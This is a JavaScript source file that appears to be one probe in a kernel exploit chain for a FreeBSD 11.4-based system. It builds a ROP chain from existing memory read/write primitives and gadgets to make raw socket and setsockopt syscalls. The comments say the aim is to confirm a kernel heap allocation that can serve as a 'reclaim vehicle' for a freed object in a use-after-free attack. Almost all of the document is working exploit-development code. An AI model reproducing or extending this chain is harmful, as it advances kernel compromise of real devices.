// probe103 — join the group first, then apply IP_MSFILTER (benign).
//
// probe102 hit EADDRNOTAVAIL because IP_MSFILTER (74) only sets the source
// filter of an *existing* membership; it does not join the group. The 11.4
// source confirms: imo_match_group() == -1 -> EADDRNOTAVAIL.
//
// This probe, for ifindex 1..4:
//   1. MCAST_JOIN_GROUP (80) with struct group_req {u32 ifindex; sockaddr_storage group}
//   2. IP_MSFILTER (74) on the same ifindex/group with INCLUDE + one source.
// A 0 on step 2 means the 128-byte kss was allocated AND kept: the controlled
// reclaim vehicle for the freed 0x68 hrt hook.
//
// No timers, no UAF; the socket dies with the process, dropping the memberships.
const P103_GROUP = 0x010101e8; // 232.1.1.1 (SSM test group), network order
const P103_SRC = 0x0100007f; // 127.0.0.1, network order

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const backing = native_context.stage.backing;
  const SOCK = b + 0x1bb10; // syscall 97
  const MOV_EDI = native_context.module + 0x25b5a51; // mov edi,[rdi]; ret

  // One 128-byte source entry (copied into the kss).
  const src = malloc(128);
  for (let i = 0; i < 128; i++) write8(src + i, 0);
  write8(src, 0x10);
  write8(src + 1, 2);
  write16(src + 2, 0);
  write32(src + 4, P103_SRC);

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  const sockSlot = (() => {
    const slot = nextSlot();
    calls.push({ address: SOCK, args: [2, 2, 0], tag: 'sock4' });
    return slot;
  })();

  const rawSetsockopt = (optname, value, length, tag) => {
    const self = nextSlot();
    calls.push({
      raw: [
        t.pop_rax, 105,
        t.pop_rdi, sockSlot,
        MOV_EDI,
        t.pop_rsi, 0,
        t.pop_rdx, optname,
        t.pop_rcx, value,
        t.pop_r8, length,
        t.pop_r9, 0,
        t.syscall_wrapper,
        t.pop_rdi, self,
        t.store_rax,
      ],
      tag,
    });
  };

  for (let ifindex = 1; ifindex <= 4; ifindex++) {
    // struct group_req: u32 gr_interface, pad, sockaddr_storage gr_group at +8.
    const gr = malloc(0x88);
    for (let i = 0; i < 0x88; i++) write8(gr + i, 0);
    write32(gr, ifindex);
    write8(gr + 8, 0x10);
    write8(gr + 9, 2);
    write16(gr + 10, 0);
    write32(gr + 12, P103_GROUP);

    // struct __msfilterreq: ifindex, fmode, nsrcs, group at +0x10, srcs at +0x90.
    const msf = malloc(0x98);
    for (let i = 0; i < 0x98; i++) write8(msf + i, 0);
    write32(msf, ifindex);
    write32(msf + 4, 1); // MCAST_INCLUDE
    write32(msf + 8, 1); // nsrcs
    write8(msf + 0x10, 0x10);
    write8(msf + 0x11, 2);
    write16(msf + 0x12, 0);
    write32(msf + 0x14, P103_GROUP);
    write64(msf + 0x90, src);

    rawSetsockopt(0x800050, gr, 0x88, 'join' + ifindex);
    rawSetsockopt(0x80004a, msf, 0x98, 'msf' + ifindex);
  }
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [];
  return calls;
}
